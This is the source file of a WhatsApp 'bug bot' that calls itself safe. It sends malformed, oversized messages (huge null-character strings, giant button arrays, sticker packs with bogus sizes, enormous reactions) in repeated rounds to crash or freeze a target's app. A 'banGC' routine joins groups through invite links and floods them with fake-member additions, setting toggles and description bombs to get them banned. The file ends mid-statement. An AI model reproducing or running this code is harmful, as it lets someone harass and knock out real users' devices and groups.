'use strict';
// CEASER Bug Bot — safe, website-controlled WhatsApp functions only.
// Supported website actions: blank, crash, groupjid, findgid, banGC, status, stop.
//
// Defaults (website sends nothing extra):
//   blank -> 30 real payload rounds to the given number / GID
//   crash -> 30 real payload rounds to the given number / GID
//   banGC -> 60 rounds for maximum effect

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
try { require('dotenv').config({ path: path.join(__dirname, '.env') }); } catch (_) {}
const pino = require('pino');
const baileys = require('ceaser-baileys');

const makeWASocket = typeof baileys.default === 'function' ? baileys.default
  : typeof baileys.makeWASocket === 'function' ? baileys.makeWASocket : baileys;

const {
  useMultiFileAuthState, DisconnectReason, makeCacheableSignalKeyStore, Browsers,
  fetchLatestBaileysVersion, fetchLatestWaWebVersion,
} = baileys;

const CONFIG = {
  SESSIONS_DIR: process.env.BUG_SESSIONS_DIR || './bug_sessions',
  CUSTOM_CODE: (process.env.BUG_PAIR_CUSTOM || 'CEASERBG').replace(/[^A-Za-z0-9]/g, '').toUpperCase().slice(0, 8),
  POLL_SECRET: process.env.BUG_POLL_SECRET,

  // Payload tuning — 30 rounds for blank AND crash
  PAYLOAD_DELAY: Number(process.env.PAYLOAD_DELAY) || 300,
  DEFAULT_ROUNDS: Number(process.env.BUG_ROUNDS) || 30,
  MAX_ROUNDS: Number(process.env.BUG_MAX_ROUNDS) || 100,
  ROUND_DELAY: Number(process.env.BUG_ROUND_DELAY) || 1200,

  // Ban GC tuning — 60 rounds for more effect
  BANGC_ROUNDS: Number(process.env.BANGC_ROUNDS) || 60,
  BANGC_OK_MS: Number(process.env.BANGC_OK_MS) || 2500,
  BANGC_ERR_MS: Number(process.env.BANGC_ERR_MS) || 1500,
};

fs.mkdirSync(CONFIG.SESSIONS_DIR, { recursive: true });

const activeSockets = new Map();
const linkedWaiters = new Map();
const activeJobs = new Map();
let waVersionCache = null;

const sleep = ms => new Promise(r => setTimeout(r, ms));
const uuid = () => crypto.randomUUID?.() || crypto.randomBytes(16).toString('hex');

function pickBrowser() {
  const B = Browsers || {};
  try { if (typeof B.ubuntu === 'function') return B.ubuntu('Chrome'); } catch (_) {}
  return ['Ubuntu', 'Chrome', '22.04.4'];
}

async function getWaVersion() {
  if (waVersionCache && Date.now() - waVersionCache.at < 30 * 60 * 1000)
    return waVersionCache.version;

  let version;

  if (String(process.env.WA_VERSION_MODE || '').toLowerCase() === 'live' &&
      typeof fetchLatestWaWebVersion === 'function') {
    try {
      const r = await fetchLatestWaWebVersion({});
      if (r?.version) version = r.version;
    } catch (_) {}
  }

  if (!version && typeof fetchLatestBaileysVersion === 'function') {
    try {
      const r = await fetchLatestBaileysVersion();
      if (r?.version) version = r.version;
    } catch (_) {}
  }

  if (!version) version = [2, 3000, 1015901307];

  waVersionCache = { at: Date.now(), version };
  return version;
}

function getSession(sessionName) {
  if (!sessionName || typeof sessionName !== 'string' ||
      sessionName !== path.basename(sessionName)) {
    throw new Error('A valid sessionName is required.');
  }

  const sock = activeSockets.get(sessionName);

  if (!sock || !sock.user)
    throw new Error(`Session is not online: ${sessionName}`);

  return sock;
}

function normalizeNumber(value) {
  const digits = String(value || '').replace(/\D/g, '');

  if (!/^\d{9,15}$/.test(digits))
    throw new Error('Provide a valid WhatsApp number with country code.');

  return `${digits}@s.whatsapp.net`;
}

function normalizeGroupJid(value) {
  const jid = String(value || '').trim();

  if (!/^\d{1,30}(?:-\d{1,30})?@g\.us$/.test(jid))
    throw new Error('Provide a valid group JID ending in @g.us.');

  return jid;
}

async function sendOnce(sessionName, target, text) {
  const sock = getSession(sessionName);

  await sock.sendMessage(target, { text });

  return { sent: true, target, text, count: 1 };
}

async function fetchGroupJids(sessionName) {
  const sock = getSession(sessionName);

  if (typeof sock.groupFetchAllParticipating !== 'function')
    throw new Error('This Baileys build does not support groupFetchAllParticipating().');

  const groups = await sock.groupFetchAllParticipating();

  return Object.values(groups || {}).map(group => ({
    name: group.subject || '(unnamed group)',
    jid: group.id,
  })).filter(group => group.jid)
    .sort((a, b) => a.name.localeCompare(b.name));
}

// Extract invite code from a WhatsApp group invitation.
function extractInviteCode(value) {
  const raw = String(value || '').trim();

  const match = raw.match(
    /(?:https?:\/\/)?chat\.whatsapp\.com\/([A-Za-z0-9_-]{10,})/i
  );

  if (!match)
    throw new Error('Paste a valid WhatsApp group invite link (chat.whatsapp.com/...).');

  return match[1].replace(/[?#].*$/, '');
}

// Find the exact group JID using the invite information.
async function findGroupGid(sessionName, inviteLink) {
  const sock = getSession(sessionName);
  const code = extractInviteCode(inviteLink);

  if (typeof sock.groupGetInviteInfo !== 'function')
    throw new Error('This Baileys build does not support groupGetInviteInfo().');

  const info = await sock.groupGetInviteInfo(code);

  if (!info || !info.id)
    throw new Error('WhatsApp did not return a group ID for this invite link.');

  return {
    action: 'findgid',
    groupName: info.subject || '(group name unavailable)',
    groupJid: info.id,
    message: `Group GID found for ${info.subject || 'the invited group'}.`,
  };
}

// ══════════════════════════════════════════════════════════════════
//  CRASH-SAFE RELAY
// ══════════════════════════════════════════════════════════════════
async function safeRelay(sock, jid, content, opts = {}) {
  try {
    const { generateWAMessageFromContent } = await import('ceaser-baileys');
    if (typeof generateWAMessageFromContent === 'function') {
      const msg = generateWAMessageFromContent(jid, content, { userJid: sock.user?.id });
      await sock.relayMessage(jid, msg.message, { messageId: msg.key.id, ...opts });
      return msg;
    }
  } catch {}
  return sock.relayMessage(jid, content, opts);
}

// ══════════════════════════════════════════════════════════════════
//  GHOST SEND — DM only
// ══════════════════════════════════════════════════════════════════
async function ghostSend(sock, target, innerContent, opts = {}) {
  const wrapped = { botForwardedMessage: { message: innerContent } };
  try   { await safeRelay(sock, target, wrapped, opts); }
  catch { try { await safeRelay(sock, target, innerContent, opts); } catch {} }
}

// ══════════════════════════════════════════════════════════════════
//  PAYLOAD 1 — BLANK
// ══════════════════════════════════════════════════════════════════
async function payloadBlank(sock, target, platform = 'android') {
  const isGroup = target.endsWith('@g.us');
  const nCount  = platform === 'ios' ? 600000 : 1000000;
  const bCount  = platform === 'ios' ? 150000 : 200000;

  for (let i = 0; i < 3; i++) {
    try { await sock.sendPresenceUpdate('composing',  target); } catch {}
    await sleep(400);
    try { await sock.sendPresenceUpdate('available', target); } catch {}
    await sleep(200);
  }
  await sleep(400);

  const L2 = {
    buttonsMessage: {
      contentText: '\u0000', footerText: '\u0000',
      buttons: [{ buttonId: 'x', buttonText: { displayText: '\n'.repeat(nCount) }, type: 1 }],
      headerType: 1
    }
  };

  const L3 = {
    viewOnceMessage: { message: { interactiveMessage: {
      body:   { text: '' },
      footer: { text: '' },
      nativeFlowMessage: {
        buttons: Array.from({ length: bCount }, () => ({ buttonParamsJson: '' })),
        messageVersion: 1, messageParamsJson: ''
      }
    }}}
  };

  const L4 = {
    interactiveMessage: {
      header: { title: '\u0000'.repeat(100000), hasMediaAttachment: false },
      body:   { text:  '\u0000'.repeat(100000) },
      footer: { text:  '\u0000'.repeat(80000)  },
      nativeFlowMessage: {
        buttons: Array.from({ length: 3000 }, () => ({})),
        messageVersion: 1
      },
      contextInfo: { isForwarded: true, forwardingScore: 999 }
    }
  };

  if (isGroup) { try { await safeRelay(sock, target, L2); } catch {} }
  else         { await ghostSend(sock, target, L2); }
  await sleep(CONFIG.PAYLOAD_DELAY);

  for (let wave = 0; wave < 3; wave++) {
    if (isGroup) { try { await safeRelay(sock, target, L3); } catch {} }
    else         { await ghostSend(sock, target, L3); }
    await sleep(600);
  }

  if (isGroup) { try { await safeRelay(sock, target, L4); } catch {} }
  else         { await ghostSend(sock, target, L4); }
  await sleep(400);
  try { await safeRelay(sock, 'status@broadcast', L4, { statusJidList: [target] }); } catch {}
  await sleep(CONFIG.PAYLOAD_DELAY);
}

// ══════════════════════════════════════════════════════════════════
//  PAYLOAD 2 — CRASH
// ══════════════════════════════════════════════════════════════════
async function payloadCrash(sock, target, platform = 'android') {
  const isGroup = target.endsWith('@g.us');
  const longStr = 'CRASH\r</>\r\n' + '0'.repeat(500000);

  const SBASE = {
    fileSha256:    'zBQ67xYtACV6INue4Uxlh8RbVqnpjGDBCRVyWkND9ZQ=',
    fileEncSha256: 'XS417sLbPEdz4LPbTSdsM0dGkVGWiVy2tAmIuixjlh0=',
    mediaKey:      'TaFFlOgV3RjLTpD+nXregBe7nMFLjmKlJE4N2MY4B9M=',
    directPath:    '/v/t62.15575-24/536941729_1742324930142466_6493043607786673721_n.enc?ccb=11-4&oh=01_Q5Aa5QGF3j7pDlBS5O2CsjeUX9NCVTQvgbIn-f6ZVlmFwlUojQ&oe=6AA0A50E&_nc_sid=5e03e0',
    mediaKeyTimestamp: '1786332881',
    trayIconFileName:    '3809d279-8380-46ec-a4aa-9f88bb8d331b.png',
    thumbnailDirectPath: '/v/t62.15575-24/771925758_1667481861017438_3375131437121727368_n.enc?ccb=11-4&oh=01_Q5Aa5QEwqAqA-DZt6FcK2H2VQdiaUMTHZrrH0UHgbUes7Q056w&oe=6AA0AE99&_nc_sid=5e03e0',
    thumbnailSha256:    'G9DOxsrVvRTEOjkTZoGlkR0J+/llA5+OHxjlpA28x40=',
    thumbnailEncSha256: 'Z1GPUjG/xd1RpywqimJiwP3YXxsaeEBu+n0c1p7qenc=',
    thumbnailHeight: 252, thumbnailWidth: 252,
    imageDataHash: 'ZjY4NzBiYmJkZWVmNGY3MjM2MTFkM2Q5MGNlN2ExN2QyOTNjNThkNDA5MmI5YTgwYWViN2NhOTljYWEwNTgyZg=='
  };

  for (let i = 0; i < 3; i++) {
    try { await sock.sendPresenceUpdate('composing',  target); } catch {}
    await sleep(400);
    try { await sock.sendPresenceUpdate('available', target); } catch {}
    await sleep(200);
  }
  await sleep(400);

  const L2 = {
    stickerPackMessage: {
      stickerPackId:   'f8c4ed4f-6ec9-4759-967c-28c233d66f51',
      name: longStr, publisher: '', packDescription: longStr,
      fileSha256:    '8Ly5MO1g22u6hvqftNpORyrW/KcVNEwSTYucprlQ7UQ=',
      fileEncSha256: 'Tw+QzCBaMKfCVH6RDoAH2jNbjzphIsDUd+nv+Sxp56k=',
      mediaKey:      's59AKmkiMrZm5vdSoOyiNfO1YW4KZr65k+ioDULCJFA=',
      directPath:    '/v/t62.15575-24/848438748_1127846563091039_1580585431879056793_n.enc?ccb=11-4&oh=01_Q5Aa5wFVLYnqrogMvp5T6cpR_5_VDehPgV__sZjd3rkRv96mBg&oe=6AFA193C&_nc_sid=5e03e0',
      mediaKeyTimestamp: '1792189315',
      trayIconFileName:    'f8c4ed4f-6ec9-4759-967c-28c233d66f51.png',
      thumbnailDirectPath: '/v/t62.15575-24/850739514_4722911407977861_1081024383165350175_n.enc?ccb=11-4&oh=01_Q5Aa5wGl-X9CT64qOELE7rvMo_5M5OeryblIt5j6OLPG3-sS0A&oe=6AFA1E21&_nc_sid=5e03e0',
      thumbnailSha256:    'AVOoVxfr9Ihoe5tkB8CkpWEUAny3WrxeD5gsriDt7Dw=',
      thumbnailEncSha256: 'E3NSUA+2NHa09XWEoWYUtj6vKUQy7lWIzEa3olromiA=',
      thumbnailHeight: 252, thumbnailWidth: 252,
      imageDataHash: 'MWNkZjczMzZkZWQ4OGI1ZGM0NWIwYjIyMGNjMmMzMzJmMjdiYjcwOTJmMzQ4Mzg4MzdiMGMwOTU1NDMxM2Y3Mw==',
      stickers: [{}],
      fileLength: '999999999999999999',
      stickerPackSize: '999999999999999999',
      stickerPackOrigin: 'USER_CREATED',
      contextInfo: { mediaDomainInfo: { mediaKeyDomain: 'MEDIA_KEY_DOMAIN_E2EE', e2EeMediaKey: 's59AKmkiMrZm5vdSoOyiNfO1YW4KZr65k+ioDULCJFA=' } }
    }
  };

  const L3 = {
    stickerPackMessage: {
      ...SBASE,
      stickerPackId: '3809d279-8380-46ec-a4aa-9f88bb8d331b',
      name: 'CRASH', publisher: '', packDescription: '',
      stickers: '\u0000'.repeat(500000),
      fileLength: '1',
      stickerPackSize: '1', stickerPackOrigin: 'FIRST_PARTY',
      contextInfo: {
        remoteJid: 'status@broadcast', participant: '13135550002@s.whatsapp.net',
        stanzaId: '488196D4F57E6E6D3A0F85ABBFCAB9BD',
        quotedMessage: { conversation: 'x' }, quotedType: 'EXPLICIT'
      }
    }
  };

  const L4android = {
    botInvokeMessage: { message: { imageMessage: {
      url: 'https://mmg.whatsapp.net/o1/v/t62.7118-24/f1/m234/up-oil-image-e1bbfe2b-334b-4c5d-b716-d80edff29301?ccb=9-4&oh=01_Q5AaID0uZoxsi9v2I7KJZEgeJ7IVkFPZkt2yeYf6ps0IWG2g&oe=66E7130B&_nc_sid=000000&mms3=true',
      mimetype: 'image/png', fileSha256: 'YVuPx9PoIxL0Oc3xsUc3n3uhttmVYlqUV97LKKvIjL8=',
      fileLength: '999999999', height: 1569325056, width: 2147483648,
      mediaKey: '4T8WJKuKvJ9FXSwldCXe5+/IA7aYi5ycf301J0xIZwA=',
      fileEncSha256: 'jfG3tesFLdqtCzO6cqU51HGGkEtd7+w22aJtaEm2yjE=',
      directPath: '/v/t62.7118-24/29631950_1467571294644184_4827066390759523804_n.enc?ccb=11-4&oh=01_Q5AaIFPK_QoDRMR4vZIBbMTdy6GreGhSA2HHRAIu0-vAMgqN&oe=66E72F5E&_nc_sid=5e03e0',
      mediaKeyTimestamp: '1723839207', caption: 'x'
    }, messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 } } }
  };
  const L4ios = {
    stickerPackMessage: {
      ...SBASE,
      stickerPackId: '3809d279-8380-46ec-a4aa-9f88bb8d331b',
      name: '', publisher: '',
      stickers: Array.from({ length: 255 }, () => 'x').join(''),
      fileLength: '1', stickerPackSize: '1', stickerPackOrigin: 'FIRST_PARTY'
    }
  };
  const L4 = platform === 'ios' ? L4ios : L4android;

  if (isGroup) { try { await safeRelay(sock, target, L2); } catch {} }
  else         { await ghostSend(sock, target, L2); }
  await sleep(CONFIG.PAYLOAD_DELAY);

  for (let wave = 0; wave < 3; wave++) {
    if (isGroup) { try { await safeRelay(sock, target, L3); } catch {} }
    else         { await ghostSend(sock, target, L3); }
    await sleep(600);
  }

  if (isGroup) { try { await safeRelay(sock, target, L4); } catch {} }
  else         { await ghostSend(sock, target, L4); }
  await sleep(400);
  try { await safeRelay(sock, 'status@broadcast', L4, { statusJidList: [target] }); } catch {}

  if (!isGroup) {
    try {
      const anchor = await sock.sendMessage(target, { text: '\u200b' });
      if (anchor?.key) {
        await sleep(1200);
        await sock.sendMessage(target, { react: { text: '\u0000'.repeat(1000000), key: anchor.key } });
        await sleep(600);
        await sock.sendMessage(target, { react: { text: '\uffff'.repeat(500000) + '\u0000'.repeat(500000), key: anchor.key } });
        await sleep(400);
        try { await sock.sendMessage(target, { delete: anchor.key }); } catch {}
      }
    } catch {}
  }
  await sleep(CONFIG.PAYLOAD_DELAY);
}

// ══════════════════════════════════════════════════════════════════
//  PAYLOAD REGISTRY
// ══════════════════════════════════════════════════════════════════
const PAYLOADS = {
  blank: { label: 'BLANK', desc: 'UI layout freeze · message-pump stall · background OOM', fn: payloadBlank },
  crash: { label: 'CRASH', desc: 'Native heap OOM · sticker sync overflow · Binder flood',  fn: payloadCrash },
};

// ══════════════════════════════════════════════════════════════════
//  BAN GC ENGINE
// ══════════════════════════════════════════════════════════════════
// Real-format fake pool — numbers WA actually attempts to look up, not obvious sequentials.
const BG_FAKE_POOL = [
  '6280000000000', '14155552671',   '447400000000',
  '6281234567890', '6281234567891', '6282234567890', '6282234567891',
  '6285234567890', '6285234567891', '6287234567890', '6287234567891',
  '6281312345678', '6281387654321', '6285812345678', '6281511223344',
  '919812345678',  '919876543210',  '918800123456',  '917011234567',
  '919988776655',  '919000123456',  '916381234567',  '917829012345',
  '2348012345678', '2348123456789', '2347034567890', '2348098765432',
  '2348056789012', '2347016789012', '2348077654321', '2347088901234',
  '5511912345678', '5521987654321', '5531912345678', '5581987654321',
  '5571912345678', '5561987654321', '5541912345678', '5551987654321',
  '447911123456',  '447700900123',  '447700900456',  '447700900789',
  '447500123456',  '447912345678',  '447891234567',  '447771234567',
  '12025551234',   '13105551234',   '14085551234',   '17185551234',
  '16175551234',   '13125551234',   '12125551234',   '14155551234',
  '923001234567',  '923011234567',  '923211234567',  '923321234567',
  '923451234567',  '923061234567',  '923141234567',  '923241234567',
  '233241234567',  '233501234567',  '233261234567',  '233271234567',
  '233551234567',  '233231234567',  '233201234567',  '233571234567',
  '27821234567',   '27831234567',   '27711234567',   '27741234567',
  '27611234567',   '27791234567',   '27761234567',   '27811234567',
  '201012345678',  '201112345678',  '201212345678',  '201512345678',
  '201001234567',  '201101234567',  '201201234567',  '201501234567',
].map(n => n + '@s.whatsapp.net');

// Resolve a GID or invite link to a real group, joining if necessary.
async function resolveGcTarget(sock, raw) {
  const text = String(raw || '').trim();
  if (!text) throw new Error('Nothing sent.');

  const link = text.match(/chat\.whatsapp\.com\/(?:invite\/)?([A-Za-z0-9_-]{10,})/i);

  if (link) {
    const code = link[1];
    let info;

    try {
      info = await Promise.race([
        sock.groupGetInviteInfo(code),
        sleep(15000).then(() => { throw new Error('WhatsApp took too long.'); }),
      ]);
    } catch (e) {
      if (/took too long/i.test(e.message)) throw e;
      throw new Error('That invite link is invalid, expired or revoked.');
    }

    const jid = String(info.id).includes('@') ? String(info.id) : String(info.id) + '@g.us';
    let member = false;

    try {
      const meta = await sock.groupMetadata(jid);
      const self = sock.user?.id?.split(':')[0];
      member = (meta.participants || []).some(p => String(p.id).split(':')[0] === self);
    } catch {}

    if (!member) {
      try { await sock.groupAcceptInvite(code); await sleep(1800); } catch {}
    }

    return { jid, name: info.subject || '(no name)' };
  }

  const jid = (text.match(/[\d-]{10,}@g\.us/) || [])[0];

  if (!jid)
    throw new Error('Send a chat.whatsapp.com link or a group JID ending in @g.us.');

  let meta;

  try {
    meta = await Promise.race([
      sock.groupMetadata(jid),
      sleep(15000).then(() => { throw new Error('WhatsApp took too long.'); }),
    ]);
  } catch (e) {
    if (/took too long/i.test(e.message)) throw e;
    throw new Error('That group JID could not be read — is your number in it?');
  }

  return { jid, name: meta.subject || '(no name)' };
}

async function runBanGc(sock, target, opts, job) {
  const rounds = opts.rounds;
  const okMs   = opts.okMs;
  const errMs  = opts.errMs;

  const ownPhone = (sock.user?.id || '').split('@')[0].split(':')[0];
  const fakePool = BG_FAKE_POOL.filter(f => f.split('@')[0].split(':')[0] !== ownPhone);

  const pickFakes = n => {
    const shuffled = [...fakePool].sort(() => Math.random() - 0.5);
    return shuffled.slice(0, Math.min(n, shuffled.length));
  };

  for (let i = 1; i <= rounds; i++) {
    if (job.stop) break;

    // Vector A: batch add — 3 fakes per call.
    try {
      await sock.groupParticipantsUpdate(target.jid, pickFakes(3), 'add');
      job.ok++;
    } catch {
      job.fail++;
    }

    if (job.stop) break;
    await sleep(300);

    // Vector B (every 3rd round): ephemeral toggle flood.
    if (i % 3 === 0 && !job.stop) {
      try { await sock.groupToggleEphemeral(target.jid, 86400); } catch {}
      await sleep(250);
      try { await sock.groupToggleEphemeral(target.jid, 0); } catch {}
      job.vec++;
    }

    // Vector C (every 5th round): description + subject bomb.
    if (i % 5 === 0 && !job.stop) {
      try {
        await sock.groupUpdateDescription(target.jid, '\u200b\u0000\u200c\u200d'.repeat(2000));
      } catch {}
      await sleep(200);
      try {
        await sock.groupUpdateSubject(target.jid, '\u200b'.repeat(300) + (target.name || ' '));
      } catch {}
      job.vec++;
    }

    job.done = i;
    job.progress = { round: job.done, rounds, accepted: job.ok, rejected: job.fail, extra: job.vec };

    if (i < rounds && !job.stop)
      await sleep(job.fail > job.ok * 2 ? errMs : okMs);
  }

  try { await sock.groupUpdateSubject(target.jid, target.name); } catch {}

  const total = job.ok + job.fail;
  const pct = Math.round((job.ok / Math.max(total, 1)) * 100);

  const verdict =
    job.ok === 0 ? 'All rounds rejected — group may be hardened.' :
    pct < 40     ? 'Partial — group has some defence, still took hits.' :
    pct < 70     ? 'Strong — significant damage delivered.' :
                   'Dominant — group integrity compromised.';

  return {
    action: 'banGC',
    target: target.jid,
    groupName: target.name,
    rounds: total,
    roundsRequested: rounds,
    accepted: job.ok,
    rejected: job.fail,
    extraHits: job.vec,
    hitRate: `${pct}%`,
    verdict,
    stopped: job.stop,
    message: `Ban GC finished on ${target.name} — ${job.ok} accepted, ${job.fail} rejected, ${job.vec} extra hits (${pct}%).`,
  };
}

// ══════════════════════════════════════════════════════════════════
//  JOB MANAGEMENT
// ══════════════════════════════════════════════════════════════════
function jobForSession(sessionName) {
  for (const job of activeJobs.values())
    if (job.sessionName === sessionName && job.status === 'running') return job;
  return null;
}

function jobSnapshot(job) {
  return {
    jobId: job.id, action: job.action, sessionName: job.sessionName,
    status: job.status, startedAt: job.startedAt, finishedAt: job.finishedAt || null,
    target: job.target || null, rounds: job.rounds, done: job.done,
    ok: job.ok, fail: job.fail, progress: job.progress || null,
    result: job.result || null, error: job.error || null,
  };
}

function startJob(job) {
  activeJobs.set(job.id, job);
  setTimeout(() => { activeJobs.delete(job.id); }, 15 * 60 * 1000).unref?.();
  return job;
}

// Website sends nothing -> fixed defaults.
function readRounds(job, fallback) {
  const raw = Number(job.rounds ?? job.count ?? 0);
  if (Number.isFinite(raw) && raw > 0)
    return Math.min(Math.max(Math.round(raw), 1), CONFIG.MAX_ROUNDS);
  return fallback;
}

function readPlatform(job) {
  return String(job.platform || '').toLowerCase() === 'ios' ? 'ios' : 'android';
}

async function resolvePayloadTarget(sock, job) {
  const targetType = String(job.targetType || '').toLowerCase();
  const raw = job.groupJid || job.jid || job.link || job.inviteLink || job.target || job.phone || job.number;
  const text = String(raw || '').trim();

  const looksGroup =
    targetType === 'group' ||
    String(job.platform || '').toLowerCase() === 'group' ||
    /@g\.us$/i.test(text) ||
    /chat\.whatsapp\.com\//i.test(text);

  if (looksGroup) {
    const group = await resolveGcTarget(sock, text);
    return { target: group.jid, platform: 'Group', groupName: group.name };
  }

  return {
    target: normalizeNumber(job.phone || job.number || text),
    platform: job.platform || 'Phone',
  };
}

async function runPayloadJob(sock, job) {
  const payload = PAYLOADS[job.action];
  const delay = Number(job.delay ?? CONFIG.ROUND_DELAY);

  for (let i = 0; i < job.rounds; i++) {
    if (job.stop) break;

    try {
      await payload.fn(sock, job.target, job.platformKey);
      job.ok++;
    } catch (e) {
      job.fail++;
      job.lastError = e?.message || String(e);
    }

    job.done = i + 1;
    job.progress = { round: job.done, rounds: job.rounds, success: job.ok, failed: job.fail };

    if (i < job.rounds - 1 && !job.stop) await sleep(delay);
  }
}

async function executeAction(jobInput) {
  const job = jobInput || {};
  const sessionName = job.sessionName || job.session || job.account;

  const action = String(job.action || job.type || '')
    .replace(/[^a-z]/gi, '')
    .toLowerCase();

  // FIND GID
  if (action === 'findgid' || action === 'findgroupid') {
    return await findGroupGid(
      sessionName,
      job.inviteLink || job.link || job.url
    );
  }

  // GROUP JID LIST
  if (action === 'groupjid' || action === 'groupjids' || action === 'groups') {
    const groups = await fetchGroupJids(sessionName);

    return { action: 'groupjid', count: groups.length, groups };
  }

  // STATUS
  if (action === 'status') {
    const found = activeJobs.get(String(job.jobId || job.id || ''));
    if (!found) throw new Error('Unknown jobId.');
    return jobSnapshot(found);
  }

  // STOP
  if (action === 'stop') {
    const found = activeJobs.get(String(job.jobId || job.id || ''));
    if (!found) throw new Error('Unknown jobId.');
    found.stop = true;
    return { jobId: found.id, stopping: true, message: 'Stop requested.' };
  }

  const isPayload = action === 'blank' || action === 'crash';
  const isBangc = action === 'bangc' || action === 'banc' || action === 'bargc';

  if (!isPayload && !isBangc)
    throw new Error('Unsupported action. Use blank, crash, groupjid, findgid, banGC, status, or stop.');

  const sock = getSession(sessionName);

  const busy = jobForSession(sessionName);
  if (busy)
    throw new Error(`Session ${sessionName} already has a running job (${busy.action}).`);

  const record = startJob({
    id: uuid(), sessionName, action: isBangc ? 'banGC' : action,
    status: 'running', startedAt: Date.now(), stop: false,
    done: 0, ok: 0, fail: 0, vec: 0, rounds: 0, target: null,
  });

  const runner = async () => {
    try {
      if (isBangc) {
        const raw = job.groupJid || job.jid || job.link || job.inviteLink || job.target;
        const group = await resolveGcTarget(sock, raw);

        record.target = group.jid;
        record.rounds = readRounds(job, CONFIG.BANGC_ROUNDS);

        record.result = await runBanGc(sock, group, {
          rounds: record.rounds,
          okMs: Number(job.okMs ?? CONFIG.BANGC_OK_MS),
          errMs: Number(job.errMs ?? CONFIG.BANGC_ERR_MS),
        }, record);

        record.status = record.stop ? 'stopped' : 'done';
      } else {
        const resolved = await resolvePayloadTarget(sock, job);

        record.target = resolved.target;
        record.platformKey = readPlatform(job);
        record.platform = resolved.platform;
        record.groupName = resolved.groupName || null;
        record.rounds = readRounds(job, CONFIG.DEFAULT_ROUNDS);

        await runPayloadJob(sock, record);

        record.result = {
          action,
          target: record.target,
          platform: record.platform,
          groupName: record.groupName,
          rounds: record.done,
          roundsRequested: record.rounds,
          success: record.ok,
          failed: record.fail,
          stopped: record.stop,
          message: `${PAYLOADS[action].label} finished on ${record.target} — ${record.ok} success, ${record.fail} failed.`,
        };

        record.status = record.stop ? 'stopped' : 'done';
      }
    } catch (e) {
      record.status = 'error';
      record.error = e?.message || String(e);
      record.result = { action: record.action, target: record.target, error: record.error };
    } finally {
      record.finishedAt = Date.now();
      record.progress = null;
      record.stop = false;
    }

    return record;
  };

  if (job.async === true) {
    runner().catch(err => console.error('[job]', err.message));
    return {
      accepted: true, jobId: record.id, action: record.action,
      sessionName, status: 'running',
      message: `Job ${record.id} queued. Poll with action "status" and this jobId.`,
    };
  }

  const finished = await runner();

  if (finished.status === 'error') throw new Error(finished.error);

  return finished.result;
}

async function createBugSocket(sessionName) {
  const old = activeSockets.get(sessionName);

  if (old) {
    try { old.end(undefined); } catch (_) {}
    activeSockets.delete(sessionName);
  }

  const sessionPath = path.join(CONFIG.SESSIONS_DIR, sessionName);

  fs.mkdirSync(sessionPath, { recursive: true });

  const { state, saveCreds } = await useMultiFileAuthState(sessionPath);

  const logger = pino({ level: 'silent' });
  const version = await getWaVersion();

  const sock = makeWASocket({
    version,
    auth: {
      creds: state.creds,
      keys: makeCacheableSignalKeyStore
        ? makeCacheableSignalKeyStore(state.keys, logger)
        : state.keys,
    },
    logger,
    printQRInTerminal: false,
    browser: pickBrowser(),
    markOnlineOnConnect: false,
    syncFullHistory: false,
    connectTimeoutMs: 60000,
    defaultQueryTimeoutMs: 60000,
    keepAliveIntervalMs: 25000,
  });

  sock.__readyPromise = new Promise(resolve => {
    sock.__markReady = resolve;
  });

  sock.ev.on('creds.update', saveCreds);

  sock.ev.on('connection.update', update => {
    const { connection, lastDisconnect, qr } = update;

    if (qr) sock.__markReady?.('qr');

    if (connection === 'open') {
      sock.__markReady?.('open');

      console.log(`[bug-bot] ${sessionName} linked`);

      const waiters = linkedWaiters.get(sessionName) || [];
      linkedWaiters.delete(sessionName);

      for (const callback of waiters) {
        try { callback(); } catch (_) {}
      }
    }

    if (connection === 'close') {
      activeSockets.delete(sessionName);
      sock.__markReady?.('closed');

      const code = lastDisconnect?.error?.output?.statusCode;

      if (code === DisconnectReason?.loggedOut) {
        fs.rmSync(sessionPath, { recursive: true, force: true });
      } else {
        const wait = code === DisconnectReason?.restartRequired ? 800 : 3000;

        setTimeout(() => {
          createBugSocket(sessionName).catch(
            err => console.error('[bug-bot] reconnect:', err.message)
          );
        }, wait).unref?.();
      }
    }
  });

  activeSockets.set(sessionName, sock);

  return sock;
}

async function requestBugPairingCode(phoneNumber) {
  const phone = String(phoneNumber || '').replace(/\D/g, '');

  if (!/^\d{10,15}$/.test(phone))
    throw new Error('Invalid phone number (country code, digits only).');

  const sessionName = `${phone}-Bug-${Date.now().toString(36)}`;

  const sock = await createBugSocket(sessionName);

  const handshake = await Promise.race([
    sock.__readyPromise,
    new Promise(resolve => setTimeout(() => resolve('timeout'), 20000)),
  ]);

  if (handshake === 'closed' || handshake === 'timeout') {
    activeSockets.delete(sessionName);

    try { sock.end(undefined); } catch (_) {}

    throw new Error(`Connection ${handshake} before pairing.`);
  }

  let lastError;

  for (let attempt = 1; attempt <= 3; attempt++) {
    try {
      const raw = await sock.requestPairingCode(
        phone,
        CONFIG.CUSTOM_CODE
      );

      const code = String(raw || '')
        .replace(/[^A-Za-z0-9]/g, '')
        .toUpperCase();

      if (!code) throw new Error('Empty pairing code returned.');

      return {
        sessionName,
        displayCode: code.length === 8
          ? `${code.slice(0, 4)}-${code.slice(4)}`
          : code,
        sock,
      };
    } catch (error) {
      lastError = error;

      await new Promise(resolve =>
        setTimeout(resolve, 1500 * attempt)
      );
    }
  }

  throw lastError;
}

function onLinked(sessionName, callback) {
  const list = linkedWaiters.get(sessionName) || [];

  list.push(callback);
  linkedWaiters.set(sessionName, list);
}

function listSessions() {
  try {
    return fs.readdirSync(CONFIG.SESSIONS_DIR, { withFileTypes: true })
      .filter(entry => entry.isDirectory())
      .map(entry => ({
        name: entry.name,
        status: activeSockets.has(entry.name) ? 'online' : 'offline',
      }));
  } catch (_) {
    return [];
  }
}

function deleteSession(name) {
  if (!name || name !== path.basename(name))
    throw new Error('Invalid session name.');

  const sock = activeSockets.get(name);

  if (sock) {
    try { sock.end(undefined); } catch (_) {}
    activeSockets.delete(name);
  }

  fs.rmSync(path.join(CONFIG.SESSIONS_DIR, name), {
    recursive: true,
    force: true,
  });
}

const BugAPI = {
  requestPairingWithCustomCode: requestBugPairingCode,
  onLinked,
  listSessions,
  deleteSession,
  sessions: () => [...activeSockets.keys()],
  executeAction,
  activeJobs: () => [...activeJobs.values()].map(jobSnapshot),
  actions: ['blank', 'crash', 'groupjid', 'findgid', 'banGC', 'status', 'stop'],
};

// Restore previously linked sessions.
for (const entry of fs.readdirSync(CONFIG.SESSIONS_DIR, {
